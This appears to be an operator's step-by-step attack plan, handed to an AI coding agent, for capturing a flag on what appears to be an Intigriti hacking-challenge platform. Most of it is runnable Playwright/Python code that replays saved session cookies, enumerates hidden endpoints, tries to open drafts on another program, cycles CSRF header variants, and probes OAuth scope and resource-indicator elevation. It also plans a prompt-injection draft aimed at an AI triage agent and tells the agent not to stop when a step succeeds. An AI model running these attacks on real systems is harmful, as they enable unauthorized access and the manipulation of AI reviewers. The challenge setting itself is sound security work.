# Pass 47 — Mirror the Create Flow, Resource-Indicator OAuth, and the Angular CSRF

**Target:** `FLAGPROJECT-MSH5B19R` — €51,337.
**Branch:** `claude/jsonrpc-relay-resilience-yhzj9q`
**Predecessor:** Pass 46 executed Hunts A/B/C/D and declared OAuth/role-injection "closed." It is not closed. Three untested paths are stronger than everything 46 ruled out.

---

## What pass 46 missed

| What 46 tested | What it DIDN'T test | Why it matters |
|---|---|---|
| READ on `submission-draft-gate` (560 combos) | **POST a new draft on `flagproject`** via `/api/core/researcher/submission/draft` | If we can OPEN a draft on flagproject, we own that draft. Draft-gate role check passes for draft OWNER. |
| Scope elevation (10 scope sets) | **RFC 8707 `resource=` + `audience=` + URI-form scopes + `offline_access`** | Resource Indicators route around pure scope rejection. Duende supports it. Standard OIDC extension. |
| Static CSRF values on POST | **Angular `XSRF-TOKEN` cookie + `X-XSRF-TOKEN` header** | The SPA uses Angular HttpClient's CSRF — a cookie written by the server, echoed back in a header. Never attempted. |
| Mentionable-users was mentioned, not fetched | Pass 46 said "I'll re-check" and didn't | Lists usernames of agents/triage we can @mention in a message. |
| The second draft `3d4308ec-...` | Not fetched | Unknown content; could be a seeded hint. |

Pass 47 pursues all of these. **Non-destructive first, destructive last.** No step costs the LCFAL1ZA slot except Step 7, which we flag separately and pause before running.

---

## Setup

```python
import asyncio, re, json, urllib.parse
from playwright.async_api import async_playwright

async def run():
    async with async_playwright() as p:
        ctx = await p.chromium.launch_persistent_context(
            user_data_dir='/tmp/pw-47', headless=True, proxy=None
        )
        page = await ctx.new_page()
        await page.goto('https://app.pwn.intigriti.rocks/researcher/')
        # Load saved researcher session cookies from /home/ubuntu/intigriti-pwn-creds/

        # Helper — sends an arbitrary request from the authed browser.
        async def req(method, url, headers=None, body=None, follow=True):
            js = """
                async ({method, url, headers, body, follow}) => {
                    const r = await fetch(url, {
                        method, headers: headers || {},
                        body: body || undefined,
                        credentials: 'include',
                        redirect: follow ? 'follow' : 'manual'
                    });
                    const text = await r.text();
                    return {
                        status: r.status, url: r.url, len: text.length,
                        hdrs: Object.fromEntries(r.headers),
                        body: text
                    };
                }
            """
            return await page.evaluate(js, {
                'method': method, 'url': url,
                'headers': headers or {}, 'body': body,
                'follow': follow
            })
```

---

## Step 1 — Fetch the second draft `3d4308ec-...`

Non-destructive. Pure info.

```python
drafts = await req('GET', '/api/core/researcher/submission/draft')
print('Full drafts list:', drafts['body'][:5000])
# Find every draft ID and title
import json as J
try:
    data = J.loads(drafts['body'])
    for d in (data.get('items') or data.get('data') or data if isinstance(data, list) else []):
        print(f"  {d.get('id')} {d.get('title')} program={d.get('programHandle') or d.get('program')}")
except Exception as e:
    print(f"  parse failed: {e}")

# Fetch each draft in full
for did in ['b916a221-90a3-47de-9db7-239db89ed687',
            '3d4308ec-...-...-...-...']:   # fill with actual ID from the list
    r = await req('GET', f'/api/core/researcher/submission/draft/{did}')
    print(f"\n  draft {did}: status={r['status']}")
    print(r['body'][:3000])
    await asyncio.sleep(2.5)
```

---

## Step 2 — Mentionable users on LCFAL1ZA

Non-destructive. The VM said "I'll re-check" and didn't. Do it now.

```python
# Try every sensible endpoint
for ep in [
    '/api/core/researcher/submission/LCFAL1ZA/mentionable-users',
    '/api/core/researcher/submission/LCFAL1ZA/mentionableUsers',
    '/api/core/researcher/submission/LCFAL1ZA/users/mentionable',
    '/api/core/researcher/submissions/LCFAL1ZA/mentionable-users',
    '/api/communication/mentions/LCFAL1ZA',
    '/api/communication/mentionable-users?submissionId=LCFAL1ZA',
    '/api/communication/users?submissionId=LCFAL1ZA',
    '/api/core/researcher/submission/LCFAL1ZA/participants',
    '/api/core/researcher/submission/LCFAL1ZA/members',
    '/api/core/researcher/submission/LCFAL1ZA/users',
]:
    r = await req('GET', ep)
    print(f"  {ep}: {r['status']} len={r['len']}")
    if r['status'] == 200:
        print(f"    {r['body'][:2000]}")
    await asyncio.sleep(2.5)

# If one of the above returns a list of users, repeat on the draft UUIDs too
for did in ['b916a221-90a3-47de-9db7-239db89ed687', '3d4308ec-...']:
    for ep_tmpl in [
        '/api/core/researcher/submission/draft/{id}/mentionable-users',
        '/api/core/researcher/submission/draft/{id}/users',
    ]:
        r = await req('GET', ep_tmpl.format(id=did))
        print(f"  {ep_tmpl.format(id=did)}: {r['status']}")
        if r['status'] == 200:
            print(f"    {r['body'][:2000]}")
        await asyncio.sleep(2.5)
```

Any 200 lists a username we can @mention — specifically relevant if any `ai_agent_*`, `*_triage`, or `*_bot` user appears.

---

## Step 3 — THE CRITICAL STEP: can we CREATE a draft on flagproject?

Non-destructive — a draft is not a submission. Deleting it is a one-call cleanup.

```python
# First: discover the correct body shape by inspecting ONE of OUR existing drafts
existing = await req('GET',
    '/api/core/researcher/submission/draft/b916a221-90a3-47de-9db7-239db89ed687')
print('Existing draft shape:')
print(existing['body'][:3000])

# Second: pull the program listing so we know flagproject's program-id format
programs = await req('GET',
    '/api/core/public/programs/flagproject/challengeoclock')
print('\nflagproject program:')
print(programs['body'][:2000])

# Third: get XSRF cookie set (step 4 does this in detail — we need it for POST)
await req('GET', '/researcher/bff/user')  # Likely sets XSRF-TOKEN
cookies_js = await page.evaluate("""() => document.cookie""")
print('Cookies after /bff/user:', cookies_js)
# Parse XSRF-TOKEN value
xsrf = None
for c in cookies_js.split('; '):
    if c.startswith('XSRF-TOKEN='):
        xsrf = c.split('=', 1)[1]
        break
print(f'XSRF: {xsrf}')

# Fourth: POST to create a draft on flagproject. Try every plausible body shape.
BODIES = [
    # Shape A: handle-based
    {'programHandle': 'challengeoclock', 'companyHandle': 'flagproject',
     'title': 'test', 'content': 'test'},
    # Shape B: program-id (we need to pull it from the public program response)
    # (fill programId from Step 3's programs response)
    # Shape C: nested program
    {'program': {'handle': 'challengeoclock', 'company': {'handle': 'flagproject'}},
     'title': 'test', 'content': 'test'},
    # Shape D: minimal
    {'program': 'flagproject/challengeoclock', 'title': 'test'},
    # Shape E: match the EXISTING draft's exact shape
    # (fill from Step 3's existing-draft shape)
]
for body in BODIES:
    r = await req('POST',
        '/api/core/researcher/submission/draft',
        headers={
            'Content-Type': 'application/json',
            'X-XSRF-TOKEN': xsrf or '',
            'X-Intigriti-Username': 'treyky',
        },
        body=J.dumps(body))
    print(f"\n  POST body={body}: {r['status']}")
    print(f"    {r['body'][:1500]}")
    await asyncio.sleep(2.5)

# If any body returns 201 or 200 with a draft ID:
#   immediately fetch GET /api/core/researcher/submission/draft/{newId}
#   and GET /api/agents/submission-draft-gate/drafts/{newId}/review
#   The second call passes the role check because we own this draft.
```

**Interpret the responses carefully:**
- `201 Created` with a draft id → **BINGO.** We're on flagproject. Immediately request AI review, immediately try to reference MSH5B19R.
- `403` → not enrolled. Possibly fixable by hitting an enrollment endpoint.
- `400`/`422` → shape wrong. Vary the body and try again.
- `409` → conflict. We may already HAVE a flagproject draft. List again.
- `404` on the endpoint itself → we need a different endpoint path for flagproject drafts.

---

## Step 4 — Angular XSRF cookie flow (the real CSRF)

Angular HttpClient writes `X-XSRF-TOKEN` from a cookie named `XSRF-TOKEN`. If we never trigger the endpoint that SETS the cookie, Angular's default behavior is to not send a CSRF header. Many backends also accept `X-CSRF-TOKEN`, `__RequestVerificationToken`, or expect it in the request body.

```python
# Step 4A — map which endpoint sets XSRF-TOKEN
for ep in ['/researcher/bff/user', '/researcher/bff/antiforgery',
           '/researcher/bff/csrf', '/researcher/', '/researcher/dashboard',
           '/api/core/researcher/profile', '/api/core/researcher/me']:
    before = await page.evaluate("()=>document.cookie")
    await req('GET', ep)
    after = await page.evaluate("()=>document.cookie")
    if before != after:
        print(f"  {ep} set/changed cookie:")
        print(f"    before: {before}")
        print(f"    after:  {after}")
    await asyncio.sleep(2.5)

# Step 4B — Decode the XSRF token (sometimes it's a JWT or signed payload)
cookies = await page.evaluate("()=>document.cookie")
for c in cookies.split('; '):
    if 'XSRF' in c.upper() or 'ANTIFORGERY' in c.upper() or 'CSRF' in c.upper():
        name, val = c.split('=', 1)
        print(f"  {name}: {val[:200]}")
        # If it has three segments separated by '.', it's a JWT — decode for intel
        parts = val.split('.')
        if len(parts) == 3:
            import base64
            try:
                payload = base64.urlsafe_b64decode(parts[1] + '==').decode()
                print(f"    JWT payload: {payload}")
            except: pass

# Step 4C — Replay the Step 3 POST with EVERY header variant
HEADER_VARIANTS = [
    {'X-XSRF-TOKEN': xsrf},
    {'X-CSRF-TOKEN': xsrf},
    {'X-CSRF': xsrf},
    {'__RequestVerificationToken': xsrf},
    {'RequestVerificationToken': xsrf},
    {'X-XSRF-TOKEN': xsrf, 'X-CSRF-TOKEN': xsrf},
]
for hvariant in HEADER_VARIANTS:
    hdrs = {'Content-Type': 'application/json', 'X-Intigriti-Username': 'treyky'}
    hdrs.update(hvariant)
    r = await req('POST', '/api/core/researcher/submission/draft',
                  headers=hdrs,
                  body=J.dumps({'programHandle': 'challengeoclock',
                                'companyHandle': 'flagproject',
                                'title': 'test'}))
    print(f"  POST headers={list(hvariant.keys())}: {r['status']} body={r['body'][:300]}")
    await asyncio.sleep(2.5)
```

---

## Step 5 — RFC 8707 Resource Indicators + audience + URI scopes

Pass 46 showed `bff-init`'s scope allow-list is tight. But OIDC supports **resource-targeted tokens** via `resource=`, which is a different code path at the IdP. Duende IdentityServer supports Resource Indicators. Also try `audience=` (Auth0-ism that some IdS configs honor).

```python
# First capture the current /connect/authorize URL via the BFF
responses = []
page.on('request', lambda req: responses.append(req.url) if 'authorize' in req.url else None)
try:
    await page.goto('https://app.pwn.intigriti.rocks/researcher/bff/login?returnUrl=/researcher/',
                    wait_until='domcontentloaded', timeout=20000)
except: pass
auth_url = next((u for u in responses if '/connect/authorize' in u), None)
print('Base authorize URL:', auth_url)

base_url, base_qs = auth_url.split('?', 1)
qs = urllib.parse.parse_qs(base_qs)

# Resource Indicators
RESOURCES = [
    'https://api.pwn.intigriti.rocks',
    'https://api.pwn.intigriti.rocks/',
    'https://api.pwn.intigriti.rocks/external/company',
    'https://api.pwn.intigriti.rocks/external/company/v2.1',
    'https://api.pwn.intigriti.rocks/api/agents',
    'https://api.pwn.intigriti.rocks/api/core',
    'company_api',  # some IdS treat scope-like strings as resource names
    'ai_agents_api',
]
for res in RESOURCES:
    q = {k: v for k, v in qs.items()}
    q['resource'] = [res]
    q['prompt'] = ['none']
    u = base_url + '?' + urllib.parse.urlencode(q, doseq=True)
    r = await req('GET', u, follow=False)
    print(f"  resource={res}: {r['status']} loc={r['hdrs'].get('location','-')[:200]}")
    await asyncio.sleep(2.5)

# audience=
for aud in ['company_api', 'ai_agents_api', 'core_platform',
            'https://api.pwn.intigriti.rocks/external/company/v2.1']:
    q = {k: v for k, v in qs.items()}
    q['audience'] = [aud]
    q['prompt'] = ['none']
    u = base_url + '?' + urllib.parse.urlencode(q, doseq=True)
    r = await req('GET', u, follow=False)
    print(f"  audience={aud}: {r['status']} loc={r['hdrs'].get('location','-')[:200]}")
    await asyncio.sleep(2.5)

# URI-form scopes
URI_SCOPES = [
    'openid profile role eh_platform offline_access',
    'openid profile role eh_platform urn:intigriti:api:company:read',
    'openid profile role eh_platform urn:intigriti:api:agents:read',
    'openid profile role eh_platform api://company/read',
    'openid profile role eh_platform api://agents/read',
    'openid profile role eh_platform api.company.read',
    'openid profile role eh_platform api.agents.read',
]
for scope in URI_SCOPES:
    q = {k: v for k, v in qs.items()}
    q['scope'] = [scope]
    q['prompt'] = ['none']
    u = base_url + '?' + urllib.parse.urlencode(q, doseq=True)
    r = await req('GET', u, follow=False)
    loc = r['hdrs'].get('location', '-')
    print(f"  scope={scope!r}: {r['status']} loc={loc[:300]}")
    await asyncio.sleep(2.5)

# Most important differentiator:
#   loc has `code=...` → BINGO. Follow the callback.
#   loc has `error=login_required` → scope accepted (would issue if logged in).
#   loc has `error=invalid_scope` → scope rejected.
#   loc has `error=invalid_target` → RESOURCE invalid but recognised (close).
#   loc has `error=invalid_resource` → same.
```

If ANY combination returns a `code=` or `error=consent_required` instead of `invalid_scope`, that's a crack. If `error=login_required` appears for a scope that includes `company_api`, that's a confirmation the IdP accepts it for `bff-init` and we need to complete the flow interactively (not with `prompt=none`).

---

## Step 6 — offline_access and refresh token upgrade

```python
# If any Step 5 variant with 'offline_access' succeeded, the BFF session may now have
# a refresh_token. Try refreshing with a changed scope.
# Duende normally restricts scope-upgrade on refresh — but misconfigurations allow it.

# Pull the current refresh token via /bff/user (if exposed) or trigger a BFF-driven refresh
# with an expanded scope.

# This is only runnable if Step 5 produced any token issuance. If not, skip.
```

---

## Step 7 — DESTRUCTIVE: AI-prompt-injection draft on flagproject (confirm with user before running)

Only run after Steps 1-6 report back. If Step 3 shows draft-create on flagproject works, this step is already executing; if Step 3 fails, Step 7 is the one-shot fallback.

**Pause before running this step.** Paste Steps 1-6 output into chat first and wait for the go-ahead.

---

## The non-negotiable instruction

**No "closed" return.** At any step, if the result isn't the flag, you report:
1. The exact request that failed / was blocked.
2. The EXACT server response (headers, status, body — not a paraphrase).
3. What that response tells us (what the server knows, what it rejected on).
4. What the next door is (don't say "nothing left" — name the next thing to try).

If Step 3 lights up a 201 with a draft ID on flagproject, **DO NOT STOP to report**. Immediately execute:
```python
newid = <the new draft id>
# A: fetch the AI review on our new flagproject draft
r = await req('GET', f'/api/agents/submission-draft-gate/drafts/{newid}/review')
# B: fetch the draft's full content (may already include references to FLAGPROJECT)
r2 = await req('GET', f'/api/core/researcher/submission/draft/{newid}')
# C: try to UPDATE the draft to reference MSH5B19R
r3 = await req('PUT', f'/api/core/researcher/submission/draft/{newid}',
    headers={'Content-Type':'application/json','X-XSRF-TOKEN':xsrf},
    body=J.dumps({'linkedSubmissionId':'FLAGPROJECT-MSH5B19R',
                  'referencedSubmission':'FLAGPROJECT-MSH5B19R',
                  'content':'See submission FLAGPROJECT-MSH5B19R'}))
# D: check messaging thread for the new draft
r4 = await req('GET', f'/api/communication/thread?draftId={newid}')
# E: list mentionable users on the new draft
r5 = await req('GET', f'/api/core/researcher/submission/draft/{newid}/mentionable-users')
```

Then come back with EVERYTHING.

---

## Operational

- Branch: `claude/jsonrpc-relay-resilience-yhzj9q`
- Rate: 1 req/2.5s minimum
- Headers: `X-Intigriti-Username: treyky` on all API requests
- Cookies: load the saved session from `/home/ubuntu/intigriti-pwn-creds/`
- Flag STRING → scratchpad only. AWS creds non-RUM → scratchpad only. Everything else commits.
- Report: FULL output for Steps 1-6. Don't summarize; paste bodies.

**The flag is reachable. Keep going.**
